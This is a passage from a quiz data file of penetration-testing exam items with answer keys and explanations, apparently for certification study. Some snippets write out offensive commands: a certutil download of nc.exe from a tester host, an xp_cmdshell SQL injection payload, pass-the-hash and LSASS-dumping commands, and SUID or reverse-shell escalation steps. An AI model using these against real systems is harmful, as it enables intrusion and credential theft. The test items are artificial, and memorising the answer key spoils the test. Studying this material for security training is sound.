        "DHCP Lease Policy"
      ],
      answerIndex: 0,
      explanation: "Explicit written authorization signed by an executive owner is mandatory before sending active probes."
    },
    {
      id: "pen-198",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should sensitive artifacts collected during a pentest (cracked passwords, NTDS dumps, PII screenshots) be encrypted and wiped after retention?",
      options: [
        "To prevent a secondary data breach if the testing firm's laptops or storage servers are compromised",
        "To avoid writing remediation guidance in the report",
        "Because encrypted files run faster in Hashcat",
        "To prevent the client from verifying findings"
      ],
      answerIndex: 0,
      explanation: "Encrypting and purging client proof-of-concept dumps minimizes liability and prevents data leaks."
    },
                                                                 {
      id: "pen-199",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by FTP (File Transfer Protocol) control connections, often checked for anonymous login:",
      answers: ["21"],
      explanation: "TCP port 21 handles FTP control commands and frequently allows anonymous login on misconfigured servers."
    },
    {
      id: "pen-200",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to scan all 65,535 TCP ports (-p-):",
      answers: ["-p-"],
      explanation: "-p- is shorthand for -p 1-65535, ensuring high-numbered non-standard ports are not missed."
    },
    {
      id: "pen-201",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the crackmapexec / netexec command below. What does --rid-brute enumerate without needing admin privileges?",
      snippet: "nxc smb 10.10.20.10 -u guest -p '' --rid-brute",
      options: [
        "Domain usernames and groups by cycling through Relative Identifiers (RIDs) over SMB/RPC",
        "Wireless WPA2 pre-shared keys on 5 GHz channels",
        "AWS IAM role trust policies",
        "Linux kernel module vulnerabilities"
      ],
      answerIndex: 0,
      explanation: "RID cycling queries sequential Security Identifiers (SIDs) via MSRPC to list valid Active Directory users and groups."
    },
    {
      id: "pen-202",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which reconnaissance tool crawls a target web application to extract endpoints, JavaScript files, forms, and hidden API routes?",
      snippet: "katana -u https://example.com -jc",
      options: [
        "Katana / GoSpider",
        "Responder",
        "Aircrack-ng",
        "Hashcat"
      ],
      answerIndex: 0,
      explanation: "Katana parses HTML and JavaScript files (-jc) to map modern single-page app routes and API endpoints."
    },
    {
      id: "pen-203",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration allows a low-privileged domain user to add up to 10 fake computer objects to the domain by default?",
      options: [
        "ms-DS-MachineAccountQuota (MAQ) Defaulting to 10",
        "SMB Signing Required on All Hosts",
        "DNSSEC Zone Signing",
        "802.1X Port Authentication"
      ],
      answerIndex: 0,
      explanation: "A non-zero MachineAccountQuota lets attackers create rogue machine accounts (with addcomputer.py) for RBCD or relay attacks."
    },
    {
      id: "pen-204",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which attack targets IPv6-enabled Windows networks where an attacker runs mitm6 to answer DHCPv6 requests, become the default IPv6 DNS server, and relay WPAD/SMB authentication?",
      options: [
        "mitm6 DHCPv6 DNS Takeover + NTLM Relay",
        "ARP Cache Poisoning",
        "BGP Route Flap",
        "Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Windows prioritizes IPv6 over IPv4 by default, allowing mitm6 to spoof IPv6 DNS replies and capture/relay NTLM auth."
    },
    {
      id: "pen-205",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an attacker registers an expired external cloud resource (such as an unclaimed GitHub Pages, Heroku, or S3 endpoint) still pointed to by a target's DNS CNAME record?",
      options: [
        "Subdomain Takeover",
        "SQL Boolean Blind Injection",
        "Clickjacking",
        "Directory Traversal"
      ],
      answerIndex: 0,
      explanation: "Dangling DNS CNAME records pointing to deleted third-party services let attackers claim the hostname and serve malicious content."
    },
    {
      id: "pen-206",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which vulnerability occurs when two concurrent HTTP requests exploit a time-of-check to time-of-use (TOCTOU) gap—such as redeeming a single-use gift card code multiple times simultaneously?",
      options: [
        "Race Condition (Limit Overrun)",
        "Stored Cross-Site Scripting",
        "XML External Entity Injection",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "Sending parallel requests via Burp Repeater single-packet attacks exploits missing database locks during balance checks."
    },
    {
      id: "pen-207",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, a tester checks /etc/exports and sees /srv/share *(rw,sync,no_root_squash). How does the tester escalate to root from their Kali machine?",
      options: [
        "Mount the NFS share on Kali as root, copy /bin/bash onto the share with chmod +s (SUID), and run it on the target",
        "Run arp -d to clear the ARP table",
        "Disable SSH on port 22",
        "Change the local DNS server to 8.8.8.8"
      ],
      answerIndex: 0,
      explanation: "no_root_squash preserves root UID 0 across NFS mounts, letting an attacker drop a root-owned SUID binary onto the target."
    },
    {
      id: "pen-208",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows credential access technique extracts plaintext passwords or NTLM hashes stored inside unattended Windows installation files (C:\\Windows\\Panther\\Unattend.xml)?",
      options: [
        "Unattend.xml Cleartext/Base64 Credential Discovery",
        "Kerberoasting",
        "DNS Zone Transfer",
        "VLAN Double Tagging"
      ],
      answerIndex: 0,
      explanation: "Automated Windows deployments often leave Administrator passwords inside Unattend.xml or sysprep.xml files."
    },
    {
      id: "pen-209",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the ligolo-ng commands below. Why do many pentesters prefer Ligolo-ng over traditional SOCKS5 proxies during internal pivoting?",
      snippet: "Kali: proxy -selfcert | Pivot: agent -connect 10.10.14.5:11601 -ignore-cert",
      options: [
        "It creates a native TUN network interface on Kali so Nmap SYN scans, ping, and Impacket work directly without proxychains",
        "It cracks WPA2 handshakes 10x faster than Hashcat",
        "It replaces Burp Suite for SQL injection testing",
        "It performs automated phishing email delivery"
      ],
      answerIndex: 0,
      explanation: "Ligolo-ng routes packets at the network layer via a TUN adapter, eliminating SOCKS proxy limitations."
    },
    {
      id: "pen-210",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless encryption protocol introduced Simultaneous Authentication of Equals (SAE / Dragonfly handshake) and mandatory Protected Management Frames (802.11w) to defeat offline dictionary cracking and deauth floods?",
      options: [
        "WPA3-Personal",
        "WEP",
        "WPA-TKIP",
        "Open Captive Portal"
      ],
      answerIndex: 0,
      explanation: "WPA3 replaces WPA2's PSK 4-way handshake with SAE and requires 802.11w management frame protection."
    },
    {
      id: "pen-211",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During an AWS assessment, a tester finds an EC2 instance running IMDSv1 instead of IMDSv2. What security control does IMDSv2 add to block simple SSRF token theft?",
      options: [
        "Requires a session-oriented HTTP PUT request with an X-aws-ec2-metadata-token-ttl-seconds header before reading metadata",
        "Disables all outbound internet access from the VPC",
        "Forces all S3 buckets to be public",
        "Encrypts IAM keys with WEP"
      ],
      answerIndex: 0,
      explanation: "IMDSv2 requires a custom PUT header and session token, blocking standard GET-based SSRF vulnerabilities."
    },
    {
      id: "pen-212",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which threat intelligence framework maps adversary tactics, techniques, and sub-techniques (such as T1003 OS Credential Dumping) to structure red team emulations and pentest reports?",
      options: [
        "MITRE ATT&CK",
        "OWASP ZAP",
        "PCI DSS",
        "SMTP"
      ],
      answerIndex: 0,
      explanation: "MITRE ATT&CK provides a standardized taxonomy of adversary behaviors used to plan and map assessment findings."
    },
    {
      id: "pen-213",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "When a critical vulnerability (such as unauthenticated RCE on a public payment server) is discovered mid-engagement, when should the tester notify the client?",
      options: [
        "Immediately via an out-of-band critical finding alert rather than waiting until the end of the multi-week test",
        "Only after all 300 pages of the final report are printed",
        "Never, unless the client asks specifically about that server",
        "By posting a screenshot in a public Discord server"
      ],
      answerIndex: 0,
      explanation: "Critical exposures require immediate escalation so the client can remediate active internet-facing threats right away."
    },
                                                                  {
      id: "pen-214",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by SMTP (Simple Mail Transfer Protocol) for mail relay and user enumeration:",
      answers: ["25"],
      explanation: "TCP port 25 is the standard SMTP mail transfer port probed with VRFY, EXPN, and RCPT TO commands."
    },
    {
      id: "pen-215",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform an aggressive scan combining OS detection, version detection, script scanning, and traceroute (-A):",
      answers: ["-A"],
      explanation: "-A enables OS detection (-O), version scanning (-sV), default NSE scripts (-sC), and traceroute in one flag."
    },
    {
      id: "pen-216",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the masscan command below. Why do pentesters use Masscan before running Nmap across massive /16 subnets?",
      snippet: "masscan 10.0.0.0/16 -p80,443,445,3389 --rate=10000",
      options: [
        "Masscan uses an asynchronous custom TCP/IP stack to sweep millions of IPs rapidly before targeted Nmap service scans",
        "Masscan cracks NTLMv2 hashes using GPU rules",
        "Masscan poisons LLMNR broadcasts on local VLANs",
        "Masscan performs authenticated SQL database dumps"
      ],
      answerIndex: 0,
      explanation: "Masscan transmits asynchronous raw packets at high speed to discover live ports quickly across large IP ranges."
    },
    {
      id: "pen-217",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which OSINT tool queries historical webpage snapshots archived over time, helping testers uncover old API endpoints, retired login pages, and leaked secrets?",
      options: [
        "Wayback Machine / waybackurls / gau",
        "Responder",
        "Aircrack-ng",
        "BloodHound"
      ],
      answerIndex: 0,
      explanation: "waybackurls and gau pull archived URLs from the Wayback Machine and Common Crawl to reveal forgotten parameters and endpoints."
    },
    {
      id: "pen-218",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack abuses weak ACL permissions (WriteOwner, WriteDACL, GenericAll, or ForceChangePassword) discovered in BloodHound to take control of a high-value group or user?",
      options: [
        "Active Directory ACL / Object Takeover Abuse",
        "DNS Zone Transfer",
        "DHCP Starvation",
        "Bluetooth Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Outbound ACL edges in BloodHound let attackers reset passwords, add themselves to groups, or grant DCSync rights."
    },
    {
      id: "pen-219",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which network attack exploits Cisco Discovery Protocol (CDP) or Link Layer Discovery Protocol (LLDP) broadcasts to leak switch models, IOS versions, management IPs, and native VLAN IDs passively?",
      options: [
        "Passive Layer-2 Discovery Protocol Sniffing (Wireshark / Yersinia)",
        "Kerberoasting",
        "SQL Time-Based Blind Injection",
        "WPS PIN Brute-Force"
      ],
      answerIndex: 0,
      explanation: "Network switches broadcast CDP/LLDP frames every 30-60 seconds, revealing exact hardware models and VLAN topology."
    },
    {
      id: "pen-220",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application uses predictable session identifiers or fails to invalidate a user's old session cookie after login, allowing an attacker who set the cookie beforehand to hijack the authenticated session?",
      options: [
        "Session Fixation",
        "Clickjacking",
        "Directory Traversal",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "Session fixation occurs when a web server accepts an attacker-supplied session ID and upgrades that same ID upon victim login."
    },
    {
      id: "pen-221",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the HTTP response header below. Which cookie security attribute prevents client-side JavaScript (such as an XSS payload) from reading document.cookie?",
      snippet: "Set-Cookie: sessionid=xyz123; Secure; HttpOnly; SameSite=Strict",
      options: [
        "HttpOnly",
        "SameSite=None",
        "Max-Age",
        "Domain"
      ],
      answerIndex: 0,
      explanation: "The HttpOnly flag blocks JavaScript access to cookies via document.cookie, mitigating session theft via XSS."
    },
    {
      id: "pen-222",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester finds a world-writable systemd service unit file (/etc/systemd/system/custom.service) running as root. How does the tester escalate?",
      options: [
        "Edit ExecStart= in custom.service to execute a reverse shell or SUID bash copy and trigger a service/system restart",
        "Run ip addr flush dev eth0",
        "Delete /etc/resolv.conf",
        "Run netstat -rn to inspect routes"
      ],
      answerIndex: 0,
      explanation: "Modifying ExecStart inside a writable root systemd unit file executes attacker commands as root when the service starts."
    },
    {
      id: "pen-223",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows post-exploitation tool (written in C#) executes Kerberoasting, AS-REP Roasting, Pass-the-Ticket, and TGT delegation abuse directly in memory on a compromised Windows host?",
      options: [
        "Rubeus",
        "Gobuster",
        "Nikto",
        "Kismet"
      ],
      answerIndex: 0,
      explanation: "Rubeus is a C# offensive Kerberos toolset used for ticket extraction, forging, renewal, and roasting attacks."
    },
    {
      id: "pen-224",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the Evil-WinRM command below. What does the -H flag allow the pentester to do against the Windows target?",
      snippet: "evil-winrm -i 10.10.20.15 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c",
      options: [
        "Authenticate via Pass-the-Hash over WinRM (port 5985) using the NT hash to get an interactive PowerShell session",
        "Brute-force wireless WPA2 handshakes",
        "Perform an unauthenticated DNS zone transfer",
        "Scan all 65,535 UDP ports"
      ],
      answerIndex: 0,
      explanation: "evil-winrm supports -H for Pass-the-Hash authentication directly into a remote Windows PowerShell shell."
    },
    {
      id: "pen-225",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless tool captures 802.11 management and data frames in monitor mode and displays nearby BSSIDs, channels, encryption types, and connected station MAC addresses?",
      snippet: "airodump-ng wlan0mon",
      options: [
        "airodump-ng",
        "sqlmap",
        "bloodhound-python",
        "impacket-secretsdump"
      ],
      answerIndex: 0,
      explanation: "airodump-ng sniffs raw 802.11 frames to map access points, channels, clients, and capture WPA2 handshakes."
    },
    {
      id: "pen-226",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "Which open-source cloud auditing tool enumerates AWS, Azure, or GCP configurations against security benchmarks to identify exposed storage buckets, overly permissive IAM policies, and unencrypted volumes?",
      options: [
        "ScoutSuite / Prowler / Pacu",
        "Aircrack-ng",
        "Responder",
        "Ettercap"
      ],
      answerIndex: 0,
      explanation: "ScoutSuite and Prowler audit multi-cloud postures, while Pacu serves as an AWS offensive exploitation framework."
    },
    {
      id: "pen-227",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which vulnerability management metric measures the percentage of systems remediated over time or tracks the average age of critical findings from discovery to closure?",
      options: [
        "Mean Time to Remediate (MTTR)",
        "Maximum Transmission Unit (MTU)",
        "Time to Live (TTL)",
        "Round-Trip Time (RTT)"
      ],
      answerIndex: 0,
      explanation: "Mean Time to Remediate (MTTR) tracks how quickly security and engineering teams close verified vulnerabilities."
    },
    {
      id: "pen-228",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should a penetration test report clearly state scope limitations, testing dates, and any constraints (such as rate-limiting or untested third-party SaaS endpoints)?",
      options: [
        "So stakeholders understand that a clean report does not guarantee zero vulnerabilities outside the tested scope and timeframe",
        "To blame the client if a server crashes",
        "To avoid providing CVSS severity scores",
        "To hide skipped testing objectives"
      ],
      answerIndex: 0,
      explanation: "Documenting scope and point-in-time constraints sets accurate expectations for leadership, auditors, and regulators."
    },
                                                                   {
      id: "pen-229",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by NFS (Network File System) on Linux servers, often enumerated with showmount -e:",
      answers: ["2049"],
      explanation: "TCP/UDP port 2049 is the default NFS port; misconfigured exports can expose sensitive files or root_squash flaws."
    },
    {
      id: "pen-230",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a TCP ACK scan (-sA) to map firewall stateful vs. stateless rule sets:",
      answers: ["-sA"],
      explanation: "-sA sends TCP ACK packets to determine whether firewall ports are filtered or unfiltered without opening sessions."
    },
    {
      id: "pen-231",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the httpx command below. Why do pentesters pipe discovered subdomains into httpx during external reconnaissance?",
      snippet: "subfinder -d target.com -silent | httpx -title -status-code -tech-detect",
      options: [
        "To probe which subdomains are actively serving HTTP/HTTPS and fingerprint status codes, page titles, and web tech",
        "To crack WPA2 wireless handshakes using GPU acceleration",
        "To poison local ARP caches on a switched network",
        "To dump Active Directory NTDS.dit hashes"
      ],
      answerIndex: 0,
      explanation: "httpx filters live web servers from raw DNS subdomain lists while capturing titles, status codes, and technologies."
    },
    {
      id: "pen-232",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which metadata extraction tool inspects downloaded PDF, DOCX, and image files from a target's public website to uncover internal usernames, software versions, and file paths?",
      snippet: "exiftool annual_report.pdf",
      options: [
        "ExifTool / FOCA",
        "Responder",
        "Aircrack-ng",
        "Hydra"
      ],
      answerIndex: 0,
      explanation: "ExifTool and FOCA extract author names, internal directory paths, and OS versions embedded inside public documents."
    },
    {
      id: "pen-233",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration occurs when SMB Signing is not enforced on member servers, allowing an attacker to relay captured NTLM authentications to execute code remotely?",
      options: [
        "SMB Signing Disabled / Not Required",
        "DNSSEC Validation Enabled",
        "802.1X EAP-TLS Authentication",
        "LDAP Channel Binding Enforced"
      ],
      answerIndex: 0,
      explanation: "Without SMB signing required, attackers can relay NTLM authentication frames to other hosts using ntlmrelayx."
    },
    {
      id: "pen-234",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Windows file holds the entire Active Directory database—including every domain user, computer, and password hash—stored at C:\\Windows\\NTDS\\NTDS.dit on Domain Controllers?",
      options: [
        "NTDS.dit",
        "etc/shadow",
        "boot.ini",
        "hosts.allow"
      ],
      answerIndex: 0,
      explanation: "NTDS.dit is the core Active Directory database file extracted via ntdsutil, Volume Shadow Copy, or DCSync."
    },
    {
      id: "pen-235",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application includes a SameSite=None cookie without the Secure flag or omits CSRF tokens, enabling cross-site state-changing requests?",
      options: [
        "Cross-Site Request Forgery (CSRF)",
        "SQL UNION Injection",
        "Directory Traversal",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "Missing anti-CSRF tokens and weak SameSite cookie policies allow malicious external sites to trigger authenticated actions."
    },
    {
      id: "pen-236",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the SQL injection payload below. Which database-specific built-in procedure on Microsoft SQL Server allows an attacker with sa privileges to execute Windows OS commands directly?",
      snippet: "'; EXEC xp_cmdshell('whoami');--",
      options: [
        "xp_cmdshell",
        "LOAD_FILE",
        "pg_sleep",
        "DBMS_LOCK"
      ],
      answerIndex: 0,
      explanation: "xp_cmdshell is a stored procedure in MSSQL that spawns a Windows command shell and returns output as rows."
    },
    {
      id: "pen-237",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester finds a writable Python library file (/usr/lib/python3.11/random.py) imported by a root-scheduled Python script. What escalation vector is this?",
      options: [
        "Python Library Hijacking",
        "Kernel Dirty COW Exploit",
        "ARP Cache Poisoning",
        "DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "Modifying a writable Python module imported by a root script executes attacker code as root when the script runs."
    },
    {
      id: "pen-238",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows privilege allows a user to read any file on the NTFS filesystem regardless of ACL permissions—commonly abused to copy locked SAM, SYSTEM, and NTDS.dit hives?",
      options: [
        "SeBackupPrivilege",
        "SeShutdownPrivilege",
        "SeChangeNotifyPrivilege",
        "SeTimeZonePrivilege"
      ],
      answerIndex: 0,
      explanation: "SeBackupPrivilege bypasses NTFS file read ACLs for backup operations, letting attackers dump registry hives and NTDS.dit."
    },
    {
      id: "pen-239",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the hashcat command below. What does -m 13100 instruct Hashcat to crack?",
      snippet: "hashcat -m 13100 kerberoast_hashes.txt rockyou.txt",
      options: [
        "Kerberos 5 TGS-REP etype 23 (Kerberoast) service account hashes",
        "Raw Linux MD5 crypt hashes",
        "WPA2 PMKID wireless handshakes",
        "JSON Web Token HS256 secrets"
      ],
      answerIndex: 0,
      explanation: "Hashcat mode 13100 cracks RC4-HMAC Kerberos TGS-REP tickets extracted during Kerberoasting."
    },
    {
      id: "pen-240",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which Bluetooth attack exploits unauthorized OBEX/AT command access to secretly read contacts, text messages, call logs, or emails from a victim's mobile device?",
      options: [
        "Bluesnarfing",
        "Bluejacking",
        "KRACK",
        "Evil Twin"
      ],
      answerIndex: 0,
      explanation: "Bluesnarfing steals private information from a Bluetooth device (whereas Bluejacking only sends unsolicited messages)."
    },
    {
      id: "pen-241",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During an AWS engagement, a tester finds an IAM user with iam:CreateAccessKey permissions on Resource: *. How can the tester escalate privileges?",
      options: [
        "Generate a new programmatic Access Key ID and Secret Access Key for an existing Administrator user",
        "Run an Nmap UDP scan against localhost",
        "Modify /etc/resolv.conf on Kali",
        "Perform an ARP spoof against AWS S3"
      ],
      answerIndex: 0,
      explanation: "iam:CreateAccessKey lets an attacker generate working API keys for higher-privileged IAM users in the account."
    },
    {
      id: "pen-242",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which testing methodology documents a structured, repeatable standard across pre-engagement, intelligence gathering, threat modeling, vulnerability analysis, exploitation, post-exploitation, and reporting?",
      options: [
        "PTES (Penetration Testing Execution Standard) / OWASP WSTG",
        "Border Gateway Protocol (BGP)",
        "Spanning Tree Protocol (STP)",
        "Simple Network Management Protocol (SNMP)"
      ],
      answerIndex: 0,
      explanation: "PTES defines the seven standard phases of a professional penetration test, while OWASP WSTG guides web testing."
    },
    {
      id: "pen-243",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "When writing remediation recommendations in a penetration test report, why should testers provide both short-term tactical mitigations and long-term architectural fixes?",
      options: [
        "So teams can block active exploitation immediately (e.g., WAF rule/config tweak) while scheduling permanent code or architecture upgrades",
        "To double the cost of the engagement",
        "To avoid explaining the vulnerability root cause",
        "Because short-term fixes make permanent fixes illegal"
      ],
      answerIndex: 0,
      explanation: "Pairing immediate tactical controls with long-term root-cause fixes reduces risk quickly without stalling engineering."
    },
                                                                   {
      id: "pen-244",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by HTTPS (HTTP over TLS), commonly tested for weak ciphers, expired certs, and web app flaws:",
      answers: ["443"],
      explanation: "TCP port 443 is the standard HTTPS port probed with sslyze, testssl.sh, and web proxies."
    },
    {
      id: "pen-245",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to output scan results in standard human-readable normal format (-oN):",
      answers: ["-oN"],
      explanation: "-oN saves Nmap output in standard readable text format (-oX saves XML, -oG saves grepable, -oA saves all three)."
    },
    {
      id: "pen-246",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the testssl.sh command below. What vulnerabilities is the pentester checking on the target HTTPS server?",
      snippet: "testssl.sh https://example.com",
      options: [
        "Deprecated TLS protocols (SSLv3, TLS 1.0/1.1), weak cipher suites, Heartbleed, POODLE, and certificate issues",
        "Local Linux SUID privilege escalation paths",
        "Active Directory Kerberoasting SPN accounts",
        "Wireless WPA2 4-way handshakes"
      ],
      answerIndex: 0,
      explanation: "testssl.sh audits TLS/SSL endpoints for weak cryptographic ciphers, deprecated protocols, and known protocol flaws."
    },
    {
      id: "pen-247",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which Windows command-line utility queries DNS records (A, MX, NS, TXT, SRV) on both Windows and Linux to locate Domain Controllers via _ldap._tcp.dc._msdcs?",
      snippet: "nslookup -type=SRV _ldap._tcp.dc._msdcs.corp.local",
      options: [
        "nslookup",
        "responder",
        "hashcat",
        "airmon-ng"
      ],
      answerIndex: 0,
      explanation: "Querying Active Directory SRV records with nslookup or dig immediately reveals the hostnames and IPs of Domain Controllers."
    },
    {
      id: "pen-248",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration occurs when LDAP Signing and LDAP Channel Binding are disabled on Domain Controllers, allowing attackers to relay SMB NTLM authentications to LDAP to grant themselves DCSync rights?",
      options: [
        "SMB-to-LDAP NTLM Relay Attack",
        "DNS Cache Poisoning",
        "ARP Table Exhaustion",
        "VLAN Double Tagging"
      ],
      answerIndex: 0,
      explanation: "Without LDAP signing and channel binding, ntlmrelayx can relay NTLM authentication to LDAP and modify domain ACLs."
    },
    {
      id: "pen-249",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which network attack sends forged IPv6 Router Advertisement (RA) messages on a local subnet to trick dual-stack hosts into routing traffic through the tester's machine?",
      options: [
        "IPv6 Router Advertisement (RA) Spoofing",
        "BGP Route Flap",
        "Kerberoasting",
        "SMTP Open Relay"
      ],
      answerIndex: 0,
      explanation: "Rogue IPv6 Router Advertisements assign the attacker's MAC as the default IPv6 gateway on unprotected LAN segments."
    },
    {
      id: "pen-250",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application uses a weak or predictable password reset token (such as an MD5 hash of the user's email or timestamp) allowing account takeover?",
      options: [
        "Insecure / Predictable Password Reset Token Generation",
        "Clickjacking",
        "Directory Traversal",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "Password reset tokens must be generated using a cryptographically secure random number generator (CSPRNG) with short expiration."
    },
    {
      id: "pen-251",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the URL below. A tester uploads an avatar image named shell.php.jpg or bypasses a client-side MIME check to upload executable server code. What vulnerability is this?",
      snippet: "POST /api/upload | Content-Disposition: form-data; name=file; filename=shell.php",
      options: [
        "Unrestricted File Upload Leading to Remote Code Execution",
        "Reflected Cross-Site Scripting",
        "Cross-Site Request Forgery",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "Failing to validate file extensions, magic bytes, and execution permissions inside upload directories allows web shell execution."
    },
    {
      id: "pen-252",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester checks /etc/passwd and /etc/shadow permissions and discovers /etc/shadow is world-readable (-rw-r--r--). What is the next step to escalate to root?",
      options: [
        "Combine /etc/passwd and /etc/shadow using unshadow and crack the root password hash offline with John the Ripper or Hashcat",
        "Run ip neigh flush all to reset ARP entries",
        "Delete /var/log/lastlog",
        "Disable SSH on TCP port 22"
      ],
      answerIndex: 0,
      explanation: "A world-readable /etc/shadow exposes salted password hashes ($6$ or $y$) for offline cracking."
    },
    {
      id: "pen-253",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which built-in binary is frequently used as a LOLBin (Living-off-the-Land Binary) to download remote payloads or encode/decode files during post-exploitation?",
      snippet: "certutil.exe -urlcache -split -f http://10.10.14 nc.exe",
      options: [
        "certutil.exe",
        "notepad.exe",
        "calc.exe",
        "mspaint.exe"
      ],
      answerIndex: 0,
      explanation: "certutil.exe is a native Windows certificate utility commonly abused as a LOLBin to transfer files over HTTP."
    },
    {
      id: "pen-254",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the CrackMapExec / NetExec command below. What does the -M lsassy module perform on compromised domain hosts?",
      snippet: "nxc smb 10.10.20.0/24 -u Administrator -p Password123! -M lsassy",
      options: [
        "Remotely dumps LSASS process memory across target hosts to extract plaintext credentials, NTLM hashes, and Kerberos tickets",
        "Scans wireless 5 GHz channels for rogue access points",
        "Performs a passive DNS zone transfer",
        "Cracks bcrypt hashes locally on Kali"
      ],
      answerIndex: 0,
      explanation: "The lsassy module automates remote LSASS credential extraction across multiple Windows machines simultaneously."
    },
    {
      id: "pen-255",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless tool puts a compatible Wi-Fi network adapter into monitor mode and kills interfering background processes like NetworkManager?",
      snippet: "airmon-ng check kill && airmon-ng start wlan0",
      options: [
        "airmon-ng",
        "sqlmap",
        "gobuster",
        "impacket-psexec"
      ],
      answerIndex: 0,
      explanation: "airmon-ng enables monitor mode (creating wlan0mon) so wireless tools can capture raw 802.11 frames."
    },
    {
      id: "pen-256",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During an AWS assessment, a tester discovers a public EBS volume snapshot or public AMI shared by the target organization. What sensitive data can be recovered by mounting that snapshot onto a tester's EC2 instance?",
      options: [
        "Source code, .env files, SSH private keys, database backups, and hardcoded secrets from the original server disk",
        "The physical street address of AWS us-east-1 data centers only",
        "All TLS private keys for amazon.com",
        "Local ARP tables from the tester's home router"
      ],
      answerIndex: 0,
      explanation: "Publicly shared cloud disk snapshots expose the entire filesystem of the source server to any AWS account."
    },
    {
      id: "pen-257",
      domain: "Engagement Management",
      type: "mc",
      prompt: "During an engagement, a tester needs to test a sensitive legacy mainframe that cannot tolerate automated vulnerability scanners. Which testing approach should be used per the Rules of Engagement?",
      options: [
        "Manual, low-impact verification or architecture/configuration review coordinated during an approved maintenance window",
        "Run Masscan at 100,000 packets per second during peak business hours",
        "Launch an automated Metasploit autopwn module",
        "Skip documenting the system completely without telling the client"
      ],
      answerIndex: 0,
      explanation: "Fragile or business-critical systems require controlled manual verification and scheduled testing windows to prevent outages."
    },
    {
      id: "pen-258",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should a penetration test report include an attestation or formal letter of assessment completion upon request?",
      options: [
        "So the client can provide proof to auditors, regulators, payment processors, or customers that an independent test was conducted without exposing raw exploit details",
        "To replace all technical remediation steps",
